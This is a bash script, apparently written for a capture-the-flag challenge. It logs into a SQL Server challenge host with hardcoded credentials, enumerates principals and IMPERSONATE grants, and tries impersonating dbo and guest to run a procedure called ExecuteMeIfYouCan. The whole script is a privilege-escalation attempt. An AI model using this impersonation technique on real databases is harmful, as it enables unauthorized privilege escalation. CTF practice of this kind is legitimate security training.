#!/usr/bin/env bash
set -euo pipefail

export DEBIAN_FRONTEND=noninteractive
if ! command -v tsql >/dev/null 2>&1; then
  apt-get update -qq
  apt-get install -y -qq freetds-bin >/dev/null
fi

HOST="challenges.ringzer0ctf.com"
PORT="10370"
USER="worker"
PASS="NorthSec2023!"

run_sql() {
  local label="$1"
  local sql="$2"
  printf '\n===== %s =====\n' "$label"
  {
    printf '%s\n' "$sql"
    printf 'go\n'
    printf 'exit\n'
  } | tsql -H "$HOST" -p "$PORT" -U "$USER" -P "$PASS" -D god
}

run_sql "database principals" "select name, type_desc, authentication_type_desc from sys.database_principals order by principal_id;"
run_sql "impersonate grant detail" "select pr.class_desc, pr.major_id, pr.permission_name, pr.state_desc, grantor.name as grantor_name, grantee.name as grantee_name, target.name as target_name from sys.database_permissions pr join sys.database_principals grantee on pr.grantee_principal_id=grantee.principal_id join sys.database_principals grantor on pr.grantor_principal_id=grantor.principal_id left join sys.database_principals target on pr.major_id=target.principal_id where pr.permission_name='IMPERSONATE';"
run_sql "try impersonation candidates" "select 'before' as marker, USER_NAME() as user_name, SUSER_SNAME() as login_name; execute as user='dbo'; select 'after dbo' as marker, USER_NAME() as user_name, SUSER_SNAME() as login_name; exec dbo.ExecuteMeIfYouCan; revert;"
run_sql "try guest impersonation" "execute as user='guest'; select 'after guest' as marker, USER_NAME() as user_name; exec dbo.ExecuteMeIfYouCan; revert;"
